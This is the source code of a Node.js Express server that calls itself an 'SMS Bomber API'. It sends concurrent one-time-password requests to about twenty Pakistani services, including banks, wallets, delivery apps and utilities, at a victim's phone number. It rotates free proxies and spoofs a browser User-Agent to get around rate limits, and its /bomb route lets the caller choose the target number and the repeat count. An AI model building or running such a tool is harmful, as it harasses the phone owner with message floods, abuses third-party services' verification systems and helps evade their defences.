const express = require('express');
const axios = require('axios');
const cors = require('cors');

const app = express();
app.use(cors()); // Frontend se aane wali requests allow karne ke liye

// --- Configuration ---
const PROXY_SOURCE_URL = "https://api.proxyscrape.com/v4/free-proxy-list/get?request=display_proxies&proxy_format=protocolipport&format=text&country=pk";
let availableProxies = []; // Store fetched proxies here

// --- Endpoints List (Tumhare Data ke Mutabiq) ---
const ENDPOINTS = [
    { name: "Foodpanda", url: "https://www.foodpanda.pk/api/v1/auth/request-otp", payload: (p) => ({ phone: `+92${p}` }), method: "POST" },
    { name: "Airlift", url: "https://api.airlift.com.pk/api/v1/users/verify-phone", payload: (p) => ({ phone: p }), method: "POST" },
    { name: "OLX", url: "https://www.olx.com.pk/api/v1/auth/send-otp", payload: (p) => ({ mobile: p, countryCode: "PK" }), method: "POST" },
    { name: "Zameen", url: "https://www.zameen.com/api/v1/user/send-otp", payload: (p) => ({ phone: p }), method: "POST" },
    { name: "Cheetay", url: "https://api.getcheetay.com/api/v1/sms/otp", payload: (p) => ({ phone: p }), method: "POST" },
    { name: "Daraz", url: "https://www.daraz.pk/api/v1/account/send-sms-code", payload: (p) => ({ mobile: `92${p}`, countryCode: "PK" }), method: "POST" },
    { name: "SadaPay", url: "https://api.sadapay.com/v1/auth/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "Nayapay", url: "https://api.nayapay.com/api/v1/auth/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "JazzCash", url: "https://www.jazzcash.com.pk/mobile-api/v1/user/login", payload: (p) => ({ mobileNumber: p }), method: "POST" },
    { name: "EasyPaisa", url: "https://www.easypaisa.com.pk/api/v1/auth/send-otp", payload: (p) => ({ mobileNumber: p }), method: "POST" },
    { name: "Careem", url: "https://go.careem.com/api/v1/auth/send-otp", payload: (p) => ({ phone_number: `+92${p}` }), method: "POST" },
    { name: "HBL", url: "https://www.hbl.com/Konnect/api/v1/sendOtp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "Ufone", url: "https://www.ufone.com.pk/api/v1/user/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "Telenor MFB", url: "https://api.tmb.com.pk/api/v1/auth/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "IWC", url: "https://www.iwc.org.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "Wah Water", url: "https://www.wahwater.com.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "LWSB", url: "https://www.lwsb.gov.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "IESCO", url: "https://www.iesco.net.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "LESCO", url: "https://www.lesco.gov.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" },
    { name: "FESCO", url: "https://www.fesco.gov.pk/api/v1/send-otp", payload: (p) => ({ mobile: p }), method: "POST" }
];

// --- Helper Functions ---

// Fetch Proxies from ProxyScrape
async function fetchProxies() {
    try {
        const response = await axios.get(PROXY_SOURCE_URL);
        if (response.status === 200 && response.data) {
            // Split by new line and remove empty lines
            const rawProxies = response.data.split('\n').filter(line => line.trim() !== '');
            if (rawProxies.length > 0) {
                availableProxies = rawProxies;
                console.log(`✅ Loaded ${availableProxies.length} proxies.`);
            }
        }
    } catch (error) {
        console.error("❌ Failed to fetch proxies:", error.message);
    }
}

// Get Random Proxy formatted for Axios
function getRandomProxy() {
    if (availableProxies.length === 0) return null;
    const randomString = availableProxies[Math.floor(Math.random() * availableProxies.length)];
    
    // Format: protocol://host:port
    const parts = randomString.split('://');
    if (parts.length < 2) return null;
    
    const protocol = parts[0];
    const hostPort = parts[1].split(':');
    
    return {
        host: hostPort[0],
        port: parseInt(hostPort[1]),
        protocol: protocol
    };
}

// Send Request to Single Endpoint
async function sendRequest(endpointConfig, phone) {
    const proxyConfig = getRandomProxy();
    
    const config = {
        headers: {
            'Content-Type': 'application/json',
            'User-Agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.0.0 Mobile Safari/537.36'
        },
        timeout: 10000, // 10 seconds
    };

    if (proxyConfig) {
        config.proxy = proxyConfig;
    }

    try {
        const payloadData = endpointConfig.payload(phone);
        
        let response;
        if (endpointConfig.method === 'POST') {
            response = await axios.post(endpointConfig.url, payloadData, config);
        } else {
            response = await axios.get(endpointConfig.url, { params: payloadData, ...config });
        }

        // Check if request was successful (Status 200 usually means OTP sent or processed)
        // Note: Some APIs return 200 even on error, so we check status code primarily.
        return {
            success: true,
            message: `Sent to ${endpointConfig.name}`,
            data: response.data
        };
    } catch (error) {
        return {
            success: false,
            message: `Failed ${endpointConfig.name}: ${error.message}`,
            error: error.response ? error.response.data : null
        };
    }
}

// --- Main Route: /bomb ---
app.get('/bomb', async (req, res) => {
    const phone = req.query.phone;
    const count = parseInt(req.query.count) || 1; // Default 1 time
    const targetEndpoints = req.query.endpoints ? req.query.endpoints.split(',') : null; // Optional: specific endpoints

    if (!phone) {
        return res.status(400).json({ status: "error", message: "Phone number required" });
    }

    // Ensure proxies are loaded at least once
    if (availableProxies.length === 0) {
        await fetchProxies();
    }

    let results = [];
    let totalSuccess = 0;
    let totalFail = 0;

    // Determine which endpoints to hit
    const targetsToHit = targetEndpoints 
        ? ENDPOINTS.filter(ep => targetEndpoints.includes(ep.name))
        : ENDPOINTS;

    // Create an array of promises for concurrency
    const promises = [];

    for (let i = 0; i < count; i++) {
        for (const ep of targetsToHit) {
            promises.push(sendRequest(ep, phone));
        }
    }

    // Execute all requests concurrently
    const responses = await Promise.all(promises);

    // Process results
    for (const resp of responses) {
        if (resp.success) {
            totalSuccess++;
        } else {
            totalFail++;
        }
        results.push(resp);
    }

    res.json({
        status: "completed",
        phone: phone,
        total_requests: responses.length,
        successful: totalSuccess,
        failed: totalFail,
        details: results
    });
});

// Start Server
const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`🚀 SMS Bomber API running on port ${PORT}`);
    // Pre-fetch proxies on startup
    await fetchProxies();
});
